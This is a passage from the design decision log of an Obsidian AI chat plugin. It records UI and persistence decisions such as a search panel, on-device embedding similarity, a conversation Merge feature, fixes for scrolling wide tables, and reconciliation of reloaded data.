2. **Auto-focus search on open.** `openHistoryView` focuses the search input immediately, so the panel opens ready to type — it *is* the search surface now, not just a browse list.
3. **Keyboard navigation added to the panel.** ↑/↓ move a `.selected` row, Enter opens it, Esc closes — recovering what the switcher had, so the auto-focused input is fully keyboard-drivable. Selection is a flat `rows[]` collected during render (group headers excluded), working in both browse and search modes.
4. **Quick switcher removed.** `HistoryController.openQuickSwitcher`, the `.p-switcher` popover markup/CSS, the `HeaderDeps.openQuickSwitcher` wiring, and the now-orphaned `getConvNameEl`, `switcherHint`, and `dateToday`/`dateYesterday` i18n keys are all deleted. The `.p-switcher-search`/`-input`/`-del`/`-fork-icon` classes stay — the panel reuses them.
5. **Title is now inert.** The header conversation title drops its click handler and the `▾` dropdown chevron and renders as plain, non-interactive text (`.p-title` loses `cursor:pointer`/hover). Clicking it does nothing.

Behaviour of the panel's search/browse itself is unchanged from ADR-106 (empty → date-grouped/fork-indented; query → flat relevance-ranked with snippets).

**Rejected / deferred:** keeping the anchored popover as a lightweight second surface (the redundancy was the problem); porting the switcher's inline per-row rename into the panel (dropped — the header pencil renames the active conversation; renaming an arbitrary conversation from the list is a rare need, revisit if asked). The command-palette `ConversationSuggestModal` stays as the third, keyboard-command entry point.

**Consequence:** one obvious way to find a conversation — a labelled loupe that opens a focused, keyboard-drivable search/browse panel. Fewer surfaces, one code path, less CSS. **Coverage:** four `tests/viewRender.test.ts` smoke tests exercise the DOM path — loupe click opens the panel with the search input focused, empty box browses (date groups) while a query switches to a flat ranked list with a snippet, ↑/↓ move the `.selected` row and Enter opens+closes, and the header title renders as an inert chevron-free `<div>`. (The fixture gained global `createDiv`/`createEl`/`createSpan`, which `HistoryController.rowSub` needs.)

### ADR-108 — Search-panel polish: headerless, focus-accent, grey active label

**Status:** Active

**Context:** After ADR-107 the `.p-history` panel still carried its old chrome — a separate header row (`arrow-left` back · title · "+"), an `✕` glyph for row delete, and the accent tint on the *active* conversation (a holdover from when the panel was a passive browse list). With the panel now the primary search surface, that chrome is redundant: the title duplicates the loupe's intent, the "+" duplicates the main header's, and tinting the *active* row conflicts with the ↑/↓ focus cue (both wanted a highlight).

**Decision:** Six small changes to `HistoryController.openHistoryView` + `styles.css`:
1. **Remove the header row** (`.p-history-head`/`.p-history-title`, and the orphaned `histTitle` i18n key).
2. **Move the back button into the search row**, to the left of the loupe.
3. **Drop the "+"** — new-conversation stays on the main header.
4. **Trash-can delete** — `setIcon(del, "trash")` replaces the `✕` glyph (`.p-switcher-del` now sizes an SVG).
5. **Accent marks focus, not active** — `.p-history-row:hover`/`.selected` take the accent tint the active row used to have (hover **and** keyboard selection, per the user).
6. **Active = grey label only** — the active conversation drops its accent background; it's indicated solely by a grey mono `.p-history-active` label (localized "aktiv"/"active", reusing `navActiveTag`). The `.p-nav-tag` class stays untouched (still used by the navigator).

**Consequence:** the panel reads as a search box first; the accent unambiguously means "the row in focus" while "which one is open" is a quiet grey tag. No behavioral change to search/browse/keyboard nav — the ADR-107 smoke tests still pass.

### ADR-109 — Related conversations via on-device semantic embeddings

**Status:** Active (M1 landed; M2/M3 to follow)

**Context:** Lexical conversation search (ADR-106) matches shared words but misses conceptual relatives (crypto ↔ blockchain, "Auto" ↔ "car"). The user wants a **"related conversations"** affordance: hovering a conversation row (long-press on mobile) reveals a relate icon; clicking it re-sorts the panel to show **only sufficiently-similar** conversations, ranked by **semantic similarity** to that source. This is the Phase-2 seam ADR-106 documented — now chosen, with **local embeddings** (no API, no data egress) as the method.

**Decision:** Port obsidian-similarity's proven engine, adapted to conversations, delivered in three milestones (one PR each) so the risky runtime lands after a fully-tested pure core:

- **M1 (this ADR) — foundation, no runtime dependency.** A pure, fully-tested `services/embedding/` core: `vectorMath` (L2-normalize → Int8-quantize → cosine / **max-pairwise cosine**), `conversationText` (chunk a conversation: lead = title + summary, then message bodies packed to a char budget), `embeddingIndex` (`IndexedConversation`, FNV `conversationContentHash`, `diffIndex` for **incremental** add/drop, compact **Int8 binary** serialize/deserialize for a `.bin` in the plugin dir), and `relatedConversations.rankRelated` (max-pairwise cosine vs a source, min-score floor, source excluded). Everything sits behind an `EmbeddingProvider` interface and is tested with fabricated vectors. The `models/embeddingModels.ts` registry (Xenova MiniLM: **English** `all-MiniLM-L6-v2` and **Multilingual** `paraphrase-multilingual-MiniLM-L12-v2`, both 384-dim) and an `embeddingModelId` setting (default Multilingual, DE+EN) are added; `mergeSettings` back-fills it.
- **M2 — runtime + UI.** The real `EmbeddingProvider` (transformers.js / onnxruntime-web), an index service that builds/persists/incrementally-updates the `.bin`, the relate icon (hover + long-press) + related-mode chip + related-sorted list in `HistoryController`, and the settings dropdown.
- **M3 — polish.** First-run model-download progress, offline/empty handling, re-index on conversation change, graceful degradation when the model can't load.

**Key design choices (M1):** *chunked + max-pairwise* (per the user — higher fidelity on long chats than one-vector-per-conversation); *Int8 quantization* (¼ the size of Float32, negligible ranking error); *content-hash incremental* (only changed conversations re-embed); *model as a user setting* (English/Multilingual). Similarity floor `DEFAULT_MIN_SCORE = 0.35` (tunable) — "only sufficiently-similar" per the user, so a weakly-related tail is hidden.

**Honest caveat (carried into M2):** the model **downloads from HuggingFace on first use** (tens of MB) — local inference, but not zero-network at setup; the multilingual model is the slower one. transformers.js bundling in an Obsidian plugin is the main M2 risk.

**Consequence:** the whole similarity/index/ranking substance is correct and tested before any heavyweight runtime is introduced; M2 can focus purely on the embedding runtime + UI against a stable, verified core.

**M2 update (landed):** added `@huggingface/transformers` and the embedding runtime. To keep the heavy ML runtime out of the plugin bundle, `esbuild.config.mjs` builds the iframe entry (`services/embedding/host/frame/bootstrap.ts` → `model.ts`, which imports transformers) as a **separate browser pass** (`write:false`, ~850 KB) and inlines it into `main.js` via the `__IFRAME_CONTENTS_PLACEHOLDER__` `define` — verified: `main.js` contains no `onnxruntime`/`huggingface` code, and the placeholder is only pulled in once the provider is actually imported (M3). `IframeEmbeddingProvider` runs the model in a hidden same-origin `about:srcdoc` iframe (obsidian-similarity's isolation) over a `texts[] → vectors[]` postMessage protocol. `ConversationIndexService` (provider + `IndexStore` injected) syncs incrementally, persists the Int8 index, and answers `getRelated` — unit-tested with a fake provider (6 tests). The chunked-vs-single decision from M1 holds; chunking happens host-side (`conversationText`) so the iframe stays a pure embedder. **Not yet verifiable here:** live model download + inference inside a real Obsidian window — deferred to M3's UI + manual check. **Deliberately deferred to M3:** plugin wiring (which inlines the 850 KB and grows `main.js`), the settings dropdown, and the relate-icon/chip/related-list UI — so M2 ships proven plumbing with zero bundle bloat and no dormant user surface.

**M3 update (landed — feature complete):** wired end-to-end and user-facing.
- **UI (`HistoryController`):** each row gains a **relate icon** revealed on hover (desktop) → *related mode*: a dismissible **"Related to ‹name›" chip** above the list, and only the conversations `getRelated` returned (min-score-filtered, most-similar first). Clearing the chip or typing in the search box exits back to browse/search. ↑/↓/Enter work over the related rows. On **touch** there is no hover, so a **long-press** (500 ms; the ensuing click is suppressed) opens an Obsidian **context menu** exposing *both* hover-only row actions — **Show similar** and **Delete** (delete omitted for the active conversation, matching the desktop row). Menu items carry the `git-compare` / `trash` icons.
- **Wiring (`main.ts`):** `getRelatedConversations(sourceId)` builds the embedding service **lazily on first use** (so the model/iframe only load when the feature is used), memoized and keyed by `embeddingModelId`; changing the model (or unload) tears down the provider. Persistence is `VaultIndexStore` — a model-keyed `.bin` in the plugin dir. A first-run `Notice` warns that the model downloads.
- **Settings:** a dropdown selects English vs Multilingual, invalidating the service on change.
- **Bundle:** importing the provider inlines the iframe bundle, so `main.js` grows ~739 KB → ~1.6 MB. This is the cost of the local model and lands only now that the feature is real.
- **Tests:** 4 `viewRender` smoke tests stub `plugin.getRelatedConversations` (so no real model runs) and assert the relate icon renders, a click opens the chip + related-only list, and clearing/typing exits.
- **Icon:** `git-compare` (relate/compare), tooltip "Related conversations" / "Ähnliche Gespräche".

**Still unverified here (inherent):** live model download + inference inside a real Obsidian window — needs a manual smoke test in the app; the code degrades gracefully (Notice on load/inference failure, exits related mode).

### ADR-110 — Post-release fixes: force WASM for embeddings, prefix-aware conversation search

**Status:** Active

**Context:** Two bugs surfaced after 2.3.0 shipped.
1. **"Show similar" reloaded the whole of Obsidian.** The embedding model (`model.ts`) auto-selected the **WebGPU** backend whenever `navigator.gpu` existed (`device: webgpu ? "webgpu" : "wasm"`, `dtype: "fp16"`). WebGPU compute in Obsidian's Electron renderer is unstable — requesting a WebGPU device crashes the GPU process, and Electron reloads the window. That's exactly the reported symptom (immediate full-app reload on invoking related mode).
2. **Search missed text that was plainly visible.** Conversation search (ADR-106) matched **exact tokens only** (`scoreRelevanceTokensWeighted` → `set.has(token)`), so typing a *partial* word as-you-type ("bound") never surfaced "boundaries", and the pre-content-search era's substring/fuzzy title matching was gone. (Also latent: `TITLE_WEIGHT` repeated the title into the haystack, but the tokenizer dedupes, so the ×3 was a silent no-op — titles didn't actually rank higher.)

**Decision:**
1. **Always use the WASM backend** (`device: "wasm"`, `dtype: "q8"`) — portable and stable, if a bit slower. WebGPU is removed from the auto-path; revisit it behind an explicit opt-in only once verified safe in Electron.
2. **Prefix-aware, IDF-weighted matching** in `rankConversations`: a query token matches a candidate token by **equality OR prefix**, so a partial word surfaces the conversation; ranking keeps smoothed IDF (rare words dominate) and now applies a real **×3 title boost** by matching against the conversation's *name* tokens directly (replacing the dead haystack repetition). `bestMatchSnippet` prefix-matches too. `conversationSearch.ts` no longer uses the shared `scoreRelevanceTokensWeighted` (note-relevance keeps it unchanged).

**Consequence:** related mode no longer risks crashing Obsidian, and search behaves like search-as-you-type again (partial words + titles surface reliably). Tests: prefix match, title-over-body ranking, prefix snippet. **Note:** live model inference in a real Obsidian window still needs the manual smoke-test — the WASM switch is the most probable crash fix, not a runtime-verified one; if a reload persists, the next signal is the developer-console error at model load.

---

### ADR-129 — The template belongs to the answer it produced, not the header

**Status:** Active

**Context:** A conversation started from a template showed `Vorlage: X` as a caption under the header title. Two problems. **Informationally**, it is a property of the header only by accident: it says what the conversation was seeded with, not which answers that template actually shaped — and the header already carries the conversation's identity (name, model, context). **Structurally**, it was the header's last flex child and displaced the "+" button, which ADR-098 had to fix with `position: absolute` plus a `position: relative` on `.p-header` — a caption held out of the layout it sits in. The turn label (ADR-067/081) is the line that already answers "what produced this message": model, time, token counts.

**Decision:** Move the template into the assistant turn micro-label and delete the header caption.

1. **Stamped per message.** `Message.templateId` is recorded at generation time, exactly like `Message.model`. Reading `Conversation.templateId` at render time would retro-label older answers whenever the template changes, or after a fork into a conversation with a different one — the meta line is a provenance record of *that* answer, and provenance must not be rewritten by later state.
2. **Rendered only where a template starts applying** — the first answer of the conversation, and again wherever a second template takes over mid-conversation (`turnTemplateCaption` compares against the previous assistant turn's template). A conversation's template is constant for most of its life, so captioning every answer would be noise on a line already carrying four fields; captioning the transition states it exactly where it is news.
3. **Legacy conversations need no migration.** Messages predating the field fall back to `Conversation.templateId` on *both* sides of the comparison, which captions exactly the first answer of an old conversation — the same result the new data produces.
4. **No role captions.** `DU` / `PYTHIA` are dropped from every turn label (superseding that part of ADR-067). The accent bubble vs. the plain body already distinguishes user from assistant; the role was the one token on the line that never told the reader anything they could not see. `turnUser`/`turnAI` removed from both locales; `templateLabel` is kept as the caption's `title` tooltip.
5. **Truncation, not wrapping.** `.p-turn-template` is its own span with `max-width: 18ch` and `text-overflow: ellipsis`, so a long template name yields before the model, time, or token counts do on a narrow sidebar.

**Alternatives rejected:** a colored chip or pill for the template (the turn label is flat mono `--text-faint` by design — a pill would compete with the user bubble's accent and the reference wikilinks); rendering it on *every* assistant turn (repetition on a line that is already four fields long, for information that changes at most once or twice per conversation); keeping it in the header but restyled (leaves the informational mismatch, and keeps a caption that has to be lifted out of the flex row it lives in).

**Consequence:** the header returns to a plain flex row (no `position: relative`, no absolutely-positioned child), and the template becomes readable at the point of use. Cost: the template is not visible while scrolled past the first answer — accepted, because it is stated at the transition and the conversation's seed is not something the reader needs on every turn. Label rendering moved to `ui/turnLabel.ts` as pure `(row, msg, conv)` functions, which paid for the new code under the ADR-097 ratchet (`sidebar.ts` 2,018 → 1,951, ceiling lowered) and made the caption rules unit-testable without mounting the view (+8 tests). Not runtime-verified in Obsidian (no live window here); build, lint, file-size and 630 tests green.

---

### ADR-130 — Merge: the inverse of Fork — a passage points at an existing conversation

**Status:** Active

**Context:** Fork (ADR-058/079/128) is one-directional. It takes a selected passage OUT of a conversation and starts a new one anchored to it, and the source then paints the origin snippet so the branch's summary can be read in place. The opposite move had no affordance at all: while reading an answer you often recognize that a passage is the same subject you already worked through *in a conversation that exists*. The only ways to act on that were to fork (creating a redundant third conversation), or to leave, search, read, and navigate back — losing the reading position and leaving nothing behind for the next read.

**Decision:** A merge link — a passage in this conversation pointed at another conversation, surfacing that conversation's summary exactly where the passage sits.

1. **Creation mirrors fork.** `Merge` sits next to `Branch` in the selection toolbar, under the identical constraints (ADR-085: assistant content only, both selection endpoints inside one `.p-msg-ai`, guarded again in the handler; ADR-096: the selection is trimmed at storage and at search, or the mark can never be re-found). `cmdMergeConversation` opens the existing `ConversationSuggestModal` — the same ranked full-text conversation search the command palette uses (ADR-106) — over every conversation except the current one.
2. **The summary is resolved before the anchor opens**, not after. If the chosen conversation has no `summaryText` and has messages, one `generateSummary` call is awaited behind a `generatingSummary` notice, so confirming a merge always lands on a populated preview. This is ADR-042's ordering decision applied to the mirror case, and for the same reason: a link that is briefly empty reads as broken.
3. **Display-only — nothing reaches the model.** A merge adds no block to the system prompt. Unlike a fork, which deliberately carries `forkedFromSummary` and `forkedFromSelection` as context, a merge is a reading aid; injecting every linked conversation's summary would tax every subsequent turn for a link the user placed once, and there can be many per conversation. A regression test in `ContextBuilder.test.ts` asserts the prompt is byte-identical with and without merges, and that a merge alone does not flip the untrusted-context guard on.
4. **Visible from both ends, like a fork.** A fork announces itself twice: the child carries a "Forked from" banner and the source paints the origin passage. A merge is the same shape reflected — the painted passage lives in the conversation that made the link, and a `.pythia-merge-banner` at the top of the conversation it points at names every conversation that merged with it, with the passage excerpt, linking back to that passage and expanding its anchor. The first iteration of this ADR shipped without the banner, which left the far end silent and was the one place merge genuinely failed to mirror fork. The inbound list is **derived on read** (`incomingMergeLinks(conversations, targetId)`, a pure exported function), never stored as a back-reference: one record with one owner means deleting a link, or the conversation holding it, can never strand a stale pointer on the other side.
5. **Stored on the conversation holding the passage.** `Conversation.merges: MergeLink[]` — `{ id, conversationId, messageId, text, occurrenceIndex, createdAt }`, the same shape as `Favorite` plus a target. This keeps the link where it paints and needs no back-reference to maintain — the banner in point 4 is computed from these same records, so the target stays a pure reader of the relationship rather than a second place to keep in sync.
6. **A third mark treatment, not a third highlighter.** Favorites own the yellow ink sweep and fork origins the accent one (ADR-090); a third fill would be illegible beside them and could overlap the same span. A merge link is a **dashed `--color-accent` underline** (`<pythia-merge class="p-merge-link">`, solid + faint accent wash on hover), which reads as "this points elsewhere", survives sitting on top of a favorite highlight, and uses only existing tokens. The custom element is for the same reason as `<pythia-fork>` (ADR-086): no theme `mark` rules to out-specify.
7. **The anchor mirrors the fork anchor, minus what does not apply.** `.p-merge-anchor` is frameless with a **dashed** 2px accent left-rule (so the two inline anchors are distinguishable at a glance), and carries the target's name, its summary, `N messages · MODEL · <date> [· outdated]`, a one-tap regenerate, an unlink button, and `Open →`. Staleness uses ADR-128's rule verbatim. Two deliberate differences from the fork anchor: **only the conversation summary is offered** (a fork anchor prefers a favorites summary; a merge target is an independently named conversation and its own recap is what was asked for), and **regeneration never renames** — it calls `generateSummary`, not `generateSummaryWithTitle`, because a fork starts life as a generic "Fork of X" and wants a real title, whereas renaming a conversation the user already named, from inside someone else's passage, would be a surprise.
8. **Both ends are kept alive.** `evictConversations` now protects any conversation that is a merge target, exactly as it protects starred conversations — the cap would otherwise silently delete the other end of a link the user placed deliberately, with nothing left on screen to explain it. A target that is deleted outright stops painting (the mark simply does not appear, as a fork origin does when its fork is deleted) while the record is retained, so a restored backup restores the link. `persistence.normalizeMerges` drops malformed entries on load, for the same reason `sanitizeMessages` exists: the paint path reads `merges` for every rendered message, so one bad record would take the message body down with it.
9. **Navigator section, shown only when it has content.** `Merged` sits between the fork tree and Favorites, collapsed by default, listing each link by its target's name with a jump-to-passage click and a hover ✕. The section is omitted entirely when there are no merges, so users who never merge gain no permanent clutter.

**Alternatives rejected:** *injecting the merged summary into the system prompt* — rejected by the user; it turns a one-time reading aid into a per-turn token cost, and the fork path already covers the case where another conversation genuinely is the context. *Copying the target's messages in* — a real content merge blows the token budget, duplicates history in two places, and has no sane reconciliation for the fork tree. *A stored back-reference on the target* — the banner is derived instead, so there is exactly one record per link and nothing to keep consistent. *Reusing the fork-origin mark and anchor with a flag* — the two would then be visually identical and mutually exclusive on the same span, and `ForkController` would grow a second mode instead of a second controller.

**Consequence:** Fork and Merge are now a matched pair: fork answers "this deserves its own conversation", merge answers "this already has one". The cost is a sixth selection-toolbar button (the toolbar is a horizontally scrolling carousel, so it absorbs one) and a third mark treatment to learn. New code: `ui/MergeController.ts` (marks, anchor, inbound banner, and the pure `incomingMergeLinks`), `repaintMergeLinks` in `HighlightPainter`, `normalizeMerges` in `persistence`, `cmdMergeConversation` in `ConversationService`, plus i18n (en/de) and CSS. Paid for under the ADR-097 ratchet by two extractions that stand on their own: `ui/longPress.ts` collapses three hand-rolled copies of the same 450 ms press-and-hold into one tested helper, `unwrapCodeFence` moves to `services/messageUtils.ts` as a pure function, and `applyAccentContrast` moves to `ui/accentContrast.ts` (it read nothing from the view but the root element, and moving it keeps `services/color.ts` DOM-free and unit-testable) — `sidebar.ts` 1,951 → 1,920, ceiling lowered. +35 tests (665). Not runtime-verified in Obsidian (no live window here); build, lint, file-size and tests green.

---

### ADR-131 — Wide tables keep their natural width and scroll, instead of being squeezed

**Status:** Active

**Context:** A reported screenshot showed a five-row, three-column table from an assistant answer rendered in a phone-width sidebar. Every cell had wrapped, and the wrapping was *mid-word*: `Messbarkeit` became `Messba / rkeit`, `Stoffwechselenergie` became `Stoffwechsele / nergie`. The table was unreadable, and the obvious request was to make it wider and scrollable, the way code blocks and rendered diagrams already are.

Investigating showed the requested mechanism was **already built**: `decorateCodeBlocks` wraps every rendered `table` in a `.p-scroll-frame` with `overflow-x: auto`, a thin scrollbar and drag-to-pan, and the CSS for that frame has existed since the "Wide table scroll containers" block was added. It has never had any visible effect. Two reasons, both necessary to fix:

1. **A table never overflows on its own.** With `table-layout: auto` a table sizes itself to its containing block, wrapping cell content as needed, rather than overflowing. So the frame's `overflow-x` had nothing to act on — the table simply shrank to 296px inside a 296px frame.
2. **Something breaks words inside cells.** ~~Obsidian themes commonly set `word-break: break-all` or `overflow-wrap: anywhere` on table cells. That is what splits a single word across lines~~ — **corrected in ADR-144: this was wrong.** The culprit was Pythia's own `.p-ai-body { word-break: break-word }`, which behaves like `overflow-wrap: anywhere` and is inherited by every cell of every rendered table. Measured with no theme loaded at all: inside `.p-ai-body` a narrow cell splits `Messbarkeit` across two line boxes; the identical cell outside it does not. The rest of the point stands and was the operative half — with words breakable a column's minimum content width collapses to one character, which is what let the table shrink so far.

**Decision:** Fix it in CSS on the table inside the existing frame, and extend the decoration to every surface that renders markdown. Three choices were put to the user and decided by them:

1. **Wrap at word boundaries with a floor width, not `nowrap`.** The alternative — one line per cell, exactly what code blocks do — produces the widest table and the most scrolling. The chosen rule keeps prose cells compact while guaranteeing no word is ever split: `overflow-wrap: normal`, `word-break: normal`, `hyphens: none`, plus `min-width: 8ch` so a short column (`gut`, `mittel`) is not crushed to one character per line by a wide neighbour. The floor is in `ch` so it tracks the cell's own font instead of assuming a pixel size, and it is a floor only: a column whose longest word is wider still gets that width.
2. **No sticky first column.** Pinning the row label while the rest scrolls was offered and declined. The whole table scrolls as one, which also matches code blocks and diagrams, neither of which pins anything.
3. **Every markdown surface, not just assistant answers.** Summary cards, the fork anchor and the merge anchor render markdown through a view callback that previously did a bare `MarkdownRenderer.render`, so a table in a summary got no treatment at all. They now go through `ui/renderMarkdown.ts`.

Specificity follows ADR-065: the rules are scoped `.pythia-view .p-scroll-frame > table th` so they out-rank Obsidian core and theme rules, which load after the plugin.

**Verification:** measured in headless Chromium at a 320px viewport, against an emulated theme forcing `word-break: break-all`, comparing the stylesheet with and without this ADR's block. (ADR-144: the emulated theme was unnecessary — Pythia's own `.p-ai-body` rule reproduces the split on its own — but it does not invalidate the measurement, which only ever asked whether this ADR's rules win against a hostile inherited value.) Line counts come from `Range.getClientRects().length`, which yields one rect per rendered line, so a single-word cell spanning two rects is proof of a mid-word break.

| | table width | frame width | scrollable | `Messbarkeit` line boxes |
|---|---|---|---|---|
| Before | 296px | 296px | no | 2 |
| After | 346px | 296px | yes | 1 |

**Alternatives rejected:** *`white-space: nowrap` on every cell* — the literal code-block treatment, and the widest possible table; rejected by the user in favour of less horizontal scrolling. *A sticky first column* — genuinely useful on a narrow panel, since scrolling right otherwise loses the row label, but declined as added complexity. *Shrinking the table's font size to fit* — hides the problem rather than fixing it, and breaks the documented type scale. *Assistant messages only* — leaves the same bug in summary cards.

**Consequence:** a wide table now behaves like the other wide content types: natural width, horizontal scroll, drag-to-pan, thin scrollbar. Cost is that a wide table must be scrolled to read in full, which is the trade the user chose over squeezing. Three helpers were extracted along the way, each now shared by more than one caller rather than living in whichever module happened to need it first: `ui/tableDecorator.ts` (`decorateTables`, idempotent via `data-decorated` so re-renders never nest frames), `ui/dragToPan.ts` (`attachDragToPan`, shared by code blocks, diagrams and tables) and `ui/renderMarkdown.ts` (`renderRichMarkdown`, replacing three identical inline callbacks in the view). That paid for the change under the ADR-097 ratchet: `sidebar.ts` 1,920 → 1,912, ceiling lowered. +8 tests (673). Not runtime-verified in Obsidian (no live window here); build, lint, file-size and tests green.

---

### ADR-132 — Keyboard avoidance only when there is a keyboard, and by padding rather than height

**Status:** Active

**Context:** A user reported a large dead strip between the composer toolbar and the bottom edge of the Pythia leaf, and supplied a second screenshot of another plugin in the same stacked mobile sidebar whose content reached the edge. Measuring the screenshots rather than eyeballing them settled it:

| | measurement |
|---|---|
| Dead strip | 185 device px = **67 CSS px** |
| Strip luminance vs panel background | 30.0 vs 34.0 — **darker**, so it is not panel background |
| Panel bottom vs Send button bottom | 4 device px = **1.4 CSS px** |
| Same region in the comparison plugin | no band above ~9 CSS px |

Two facts follow. The strip is *uncovered leaf*, not padding inside the panel, because it does not have the panel's background. And the panel is cut off barely below the Send button, which means the input area's own bottom padding — a minimum of 8 CSS px, and `env(safe-area-inset-bottom)` where that is larger, mandated by hard rule 7 — is being clipped. Both require the pane to have an explicit height smaller than its content, with `.pythia-view { overflow: hidden }` cropping the remainder.

Exactly one thing sets a height there: `adjustForKeyboard`. It computed `containerBottom - (visualViewport.offsetTop + visualViewport.height)` and, whenever positive, shrank the pane by it — on every `visualViewport` resize and scroll, on focus and on blur, and once at open. Nothing in it tested whether a keyboard was actually present. Its own header comment described applying *padding*; the implementation had drifted to setting *height*.

The at-rest case is where that goes wrong. In a stacked sidebar the Pythia leaf is not the bottom-most thing on screen: other leaves and Obsidian's own chrome are below it. The difference the function measures is then simply "how much screen exists below this panel", which is not an obstruction and must not be subtracted from the panel.

**Decision:**

1. **Gate on a real keyboard.** `ui/keyboardInset.ts` exposes the rule as a pure function. A soft keyboard shrinks the visual viewport by at least ~250px on any phone; Obsidian's bottom chrome and the home indicator are tens of pixels. `MIN_KEYBOARD_INSET = 120` sits between the two. Below it the function returns 0 and the panel is left exactly as the layout made it. The home indicator keeps being handled where it always was, by the input area's `env(safe-area-inset-bottom)` padding, so hard rule 7 is untouched.
2. **Apply `padding-bottom`, not `height`.** This is what the code's comment always claimed. Padding lifts the content while the element still occupies and paints its whole leaf, so no strip of background can be uncovered, and `overflow: hidden` has nothing to clip — in particular it can no longer crop the safe-area padding it is supposed to coexist with. Both properties are still cleared on every call, which also heals a panel left shrunken by an older build.
3. **The rule is pure and unit-tested.** `visualViewport` and a soft keyboard cannot be reproduced headlessly, and this is precisely the part that was wrong, so the arithmetic is separated from the DOM and covered by 8 tests: at rest, the stacked-sidebar geometry that caused the bug, a sub-threshold shrink, a real keyboard, partial coverage, a panel entirely above the keyboard, a scrolled visual viewport, and rounding.

**Alternatives rejected:** *Removing the input area's safe-area padding* — an earlier diagnosis in this same session blamed a double compensation between that padding and this function, and the measurements above disproved it: the padding is being clipped, not doubled. It is also a hard rule. *Keeping the height-shrink but clamping it* — leaves the mechanism that uncovers leaf background and clips padding, just with a smaller blast radius. *Dropping keyboard avoidance altogether* — the panel would sit under the keyboard when Pythia is the full-height leaf, which is the case the function was written for and which still needs it.

**Consequence:** the panel fills its leaf at rest, matching every other plugin in the sidebar, and the workaround the user had adopted — collapsing the composer to reclaim space — is no longer needed for that purpose. Residual risk, stated plainly: the removed at-rest correction was added deliberately, its commit message citing "Obsidian's own bottom chrome (tab bar, home indicator)". If some full-screen layout really did depend on it, the composer could sit a few pixels low there; the safe-area padding is the intended remedy and raising `MIN_KEYBOARD_INSET`'s companion behaviour would be the fallback. Not runtime-verified in Obsidian (no live window here); build, lint, file-size and 681 tests green.

---

### ADR-133 — Reloading data.json reconciles with memory instead of replacing it

**Status:** Active

**Context:** A user reported that an assistant answer they had seen on screen — and screenshotted — was gone roughly ninety minutes later. The user prompt that produced it was still in the conversation, as was every earlier turn, so they re-sent the prompt. Losing a completed answer is the most serious class of bug this plugin can have, because the work is unrecoverable and the user only finds out later.

The send path is not at fault: the assistant message is pushed onto `conv.messages` and `await conversationStore.save(conv)` runs immediately, the debounce is 300ms, and `onunload` flushes. The loss happens after the write.

`watchDataJson` polls data.json every five seconds and treats any mtime newer than the last seen value, outside a three-second own-write window, as an external change — then calls `reloadFromDisk`. Its own comment records that this fires *constantly* on iCloud and Obsidian Sync vaults, which is why the reload was made silent. `reloadFromDisk` called `cancelPendingPersist()` and then `loadPluginData()`, whose final act was:

```ts
p.conversations = loaded;
```

A wholesale replace, with no comparison against what was in memory. The only guard, `shouldRefuseLoad`, covers one specific catastrophe — disk came back with zero conversations while memory had some, the iCloud eviction case. It says nothing about a disk copy that merely lags memory. So a sync that rewrote data.json with an older snapshot, or a write that had not yet landed, replaced fresher state; the cancelled persist meant nothing rewrote it; and the next save wrote the rolled-back list back out, making it permanent. The signature of that failure is precisely the one reported: the conversation survives, its history survives, its newest turn does not.

**Decision:** reconcile the two lists rather than letting either win outright. `mergeConversations(memory, disk)` in `services/persistence.ts` is pure and unit-tested, and applies four rules:

1. **Newer `updatedAt` wins, per conversation.** ISO 8601 sorts chronologically, so the comparison is a string compare; a missing timestamp sorts oldest, which is the safe direction because it loses only to a copy that actually carries one.
2. **Ties go to memory**, which may hold edits not yet stamped onto disk.
3. **A conversation on only one side is kept, never treated as deleted.** Without tombstones, "deleted on another device" and "created here and not yet saved" are indistinguishable, and resurrecting a deleted conversation is a far smaller harm than destroying one the user is still writing in. Deletes on this device are unaffected, since `ConversationStore.delete` removes from memory and persists in the same step, leaving neither side holding it.
4. **Disk order is preserved and memory-only conversations are appended.** The app reads `conversations[length - 1]` as "most recent", so unsaved conversations belong at the end. With memory empty the result is exactly the disk list, so startup is unchanged.

Whatever memory won is marked dirty and flushed at the end of `reloadFromDisk`, so the stale file is corrected rather than left to be fixed by the user's next edit.

Two supporting fixes, both of which made spurious reloads more likely and so widened the window:

- **The own-write stamp is taken after `saveData` resolves as well as before.** It was only taken before. `saveData` can take seconds on mobile with a large data.json, so the mtime bump could land outside the three-second window and the plugin would re-read its own write as external.
- **The watcher seeds its mtime baseline from the file rather than from `Date.now()`.** data.json is routinely older than the moment the plugin loads, and a clock-based baseline could mask the next genuinely external write.

**Alternatives rejected:** *Flushing memory over disk before reloading* — symmetrical to the original bug, and clobbers a real change from another device. *Refusing any reload whose disk copy is older* — coarser than per-conversation reconciliation and throws away legitimately newer conversations that arrive in the same file. *Dropping the watcher* — cross-device sync stops working, and the watcher is not the defect; replacing state without comparing it is. *Tombstones for deletions* — the correct long-term answer for distinguishing a delete from an unsaved creation, but a persisted-format change that this fix does not need.

**Consequence:** a stale data.json can no longer roll a conversation back, and a pending write can no longer be discarded by a background reload. The accepted cost is rule 3: deleting a conversation on one device while another device holds it unsynced can resurrect it, which is visible, reversible, and strictly preferable to silent loss. +10 tests (690). Not runtime-verified in Obsidian (no live window here); build, lint, file-size and tests green. The report cannot be reproduced headlessly, so this is a fix to a provable defect on the path that produces exactly the reported symptom, not a confirmed reproduction of that specific incident.

---

### ADR-134 — Correcting ADR-131 and ADR-132: tables that still did not scroll, space that was never uncovered leaf

**Status:** Active. Supersedes the table sizing of ADR-131 and withdraws ADR-132's claim about the composer dead space.

**Context:** 2.10.1 shipped both fixes and the user reported that neither had changed anything. They were right, and the two failures have different shapes worth recording separately.

**1. The table fix was incomplete, and its test was too weak to notice.**

ADR-131 gave the table `max-width: none`, on the reasoning that Obsidian caps rendered tables and the cap had to be lifted before the table could exceed its frame. True, and still necessary. But lifting a cap does not make a table want to be wider: with `table-layout: auto` a table sizes itself to its containing block and wraps cell content to fit. So it went on fitting the panel, and absorbed a 200-character cell by turning that column into eighteen lines and the row into 399px of vertical scrolling.

The measurement that "proved" ADR-131 asked whether the frame scrolled at all. It did — by 31px, entirely from the `min-width: 8ch` floors. A binary "scrolls: true" was satisfied by a result no reader would call fixed.

**Decision:** `width: max-content` on the table, so it takes the width its columns actually want, plus `max-width: 32ch` per cell as the cap that makes that usable. Without the cap a single long cell would set the table's width and the row would be one endless line; with it, long text wraps at a readable measure and the neighbouring columns keep their natural width. Measured at a 320px panel against a theme forcing `word-break: break-all`:

| | table width | frame | row height | lines in the long cell |
|---|---|---|---|---|
| ADR-131 as shipped | 327px | 296px | 399px | 18 |
| ADR-134 | 469px | 296px | 163px | 7 |

